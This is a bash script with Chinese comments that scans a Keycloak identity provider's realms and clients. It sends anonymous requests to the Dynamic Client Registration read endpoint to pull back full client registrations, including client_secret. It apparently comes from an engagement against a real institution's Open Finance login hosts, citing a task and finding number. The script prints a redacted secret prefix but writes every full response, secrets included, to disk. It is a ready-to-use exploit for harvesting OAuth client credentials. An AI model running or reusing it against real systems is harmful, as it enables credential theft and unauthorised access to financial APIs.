#!/usr/bin/env bash
# Keycloak DCR 读端点零鉴权泄露 client_secret —— 多 realm / 多认证主机枚举版
# 依据: task#31 / finding_id=1577（同一机构除 login.<host>(realm=internet) 外，另有 loginx.<host> 承载
#        Open Finance 专用 realm，DCR 读端点在同一 realm 的多个 client 上均匿名回 200 完整注册响应）
# 用法: ./kc_dcr_realm_scan.sh <IDP_HOST> <IP> <REALM> <CLIENT_ID> [CLIENT_ID...]
# 注意: 本机有代理时必须 --noproxy '*'；不要用 mitmproxy（部分前置在握手期阻断）
set -u
HOST="${1:?host}"; IP="${2:?ip}"; REALM="${3:?realm}"; shift 3
UA='curl/7.81.0'

echo "=== [0] realm 元数据（先确认 realm 存在且匿名可读） ==="
curl -sS --noproxy '*' --resolve "$HOST:443:$IP" -H "User-Agent: $UA" \
  "https://$HOST/auth/realms/$REALM" -o realm.json -w 'realm -> %{http_code} %{size_download}B\n'
python3 - <<'PY'
import json,sys
try:
    j=json.load(open('realm.json'))
    print('   realm=%s tokens-not-before=%s' % (j.get('realm'), j.get('tokens-not-before')))
except Exception as e:
    print('   非 JSON:', open('realm.json','rb').read()[:160])
PY

echo "=== [0b] OIDC 元数据（确认 DCR 开启 + 支持的 grant_types） ==="
curl -sS --noproxy '*' --resolve "$HOST:443:$IP" -H "User-Agent: $UA" \
  "https://$HOST/auth/realms/$REALM/.well-known/openid-configuration" \
  -o oidc.json -w 'well-known -> %{http_code} %{size_download}B\n'
python3 - <<'PY'
import json
j=json.load(open('oidc.json'))
print('   issuer=%s' % j.get('issuer'))
print('   registration_endpoint=%s' % j.get('registration_endpoint'))
print('   grant_types_supported=%s' % j.get('grant_types_supported'))
PY

echo "=== [1] 逐个 client 打 DCR 读端点（零 Authorization / 零 Cookie） ==="
for CID in "$@"; do
  OUT="dcr_${CID}.json"
  curl -sS --noproxy '*' --resolve "$HOST:443:$IP" -D "dcr_${CID}.hdr" \
    -H "User-Agent: $UA" -H 'Accept: application/json' \
    "https://$HOST/auth/realms/$REALM/clients-registrations/openid-connect/$CID" \
    -o "$OUT" -w "[$CID] -> %{http_code} %{size_download}B\n"
  python3 - "$OUT" <<'PY'
import json,sys
p=sys.argv[1]
raw=open(p,'rb').read()
try: j=json.loads(raw)
except Exception:
    print('    non-JSON:', raw[:200]); raise SystemExit
if 'client_secret' in j:
    s=j['client_secret']
    print('    LEAK client_id=%s auth=%s secret=<REDACTED> len=%d prefix=%s...' %
          (j.get('client_id'), j.get('token_endpoint_auth_method'), len(s), s[:4]))
    print('    redirect_uris=%s' % j.get('redirect_uris'))
    print('    grant_types=%s' % j.get('grant_types'))
elif 'error' in j:
    print('    401/错误分叉: error=%s desc=%s' % (j.get('error'), j.get('error_description')))
else:
    print('    其它字段:', list(j)[:10])
PY
  sleep 2
done
# 判据: 目标 client 200 + JSON 含 client_secret/redirect_uris/token_endpoint_auth_method
# 对照: 同 realm 其它 client 401 "Failed to authenticate client" 或 "Not authorized to view client"